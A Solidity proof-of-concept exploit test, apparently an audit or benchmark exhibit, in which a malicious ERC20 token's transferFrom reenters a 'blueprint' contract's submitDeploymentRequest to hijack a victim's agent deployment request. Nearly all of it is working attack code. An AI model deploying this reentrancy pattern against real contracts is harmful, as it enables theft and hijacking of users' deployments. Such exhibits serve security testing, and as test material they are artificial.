// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IERC20Like_213_L07_r2 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IBlueprintSubmit_213_L07_r2 {
    function submitDeploymentRequest(bytes32 projectId, bytes32 requestID) external returns (bool);
}

contract MaliciousToken_213_L07_r2 is IERC20Like_213_L07_r2 {
    mapping(address => uint256) private _balances;
    mapping(address => mapping(address => uint256)) private _allowances;
    uint256 private _totalSupply;

    address public blueprint;
    bytes32 public projectId;
    bytes32 public requestID;
    address public victim;
    bool public hookSucceeded;
    bool private triggered;

    function configure(address _blueprint, bytes32 _projectId, bytes32 _requestID, address _victim) external {
        blueprint = _blueprint;
        projectId = _projectId;
        requestID = _requestID;
        victim = _victim;
    }

    function mint(address to, uint256 amount) external {
        _balances[to] += amount;
        _totalSupply += amount;
    }

    function totalSupply() external view returns (uint256) {
        return _totalSupply;
    }

    function balanceOf(address a) external view returns (uint256) {
        return _balances[a];
    }

    function allowance(address o, address s) external view returns (uint256) {
        return _allowances[o][s];
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(_balances[msg.sender] >= amount, "bal");
        _balances[msg.sender] -= amount;
        _balances[to] += amount;
        return true;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        _allowances[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool) {
        if (!triggered && sender == victim) {
            triggered = true;
            try IBlueprintSubmit_213_L07_r2(blueprint).submitDeploymentRequest(projectId, requestID) {
                hookSucceeded = true;
            } catch {}
        }
        require(_balances[sender] >= amount, "bal");
        require(_allowances[sender][msg.sender] >= amount, "allow");
        _balances[sender] -= amount;
        _balances[recipient] += amount;
        _allowances[sender][msg.sender] -= amount;
        return true;
    }
}

contract Exploit_213_L07_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        string memory base64Proposal = "base64Proposal";
        string memory serverURL = "serverURL";
        bytes32 pid = keccak256("reentrancy-project");

        bytes32 reqId = keccak256(
            abi.encodePacked(block.timestamp, victim, base64Proposal, block.chainid, pid, uint256(0))
        );

        MaliciousToken_213_L07_r2 token = new MaliciousToken_213_L07_r2();
        token.configure(address(blueprint), pid, reqId, victim);

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);

        token.mint(victim, 100e18);
        vm.prank(victim);
        token.approve(address(blueprint), 100e18);

        vm.prank(victim);
        blueprint.createAgentWithToken(pid, base64Proposal, address(0), serverURL, address(token));

        (, address worker) = blueprint.requestDeploymentStatus(reqId);
        assertTrue(token.hookSucceeded(), "reentrant submit did not succeed");
        assertEq(worker, attacker, "attacker is not worker");
    }
}
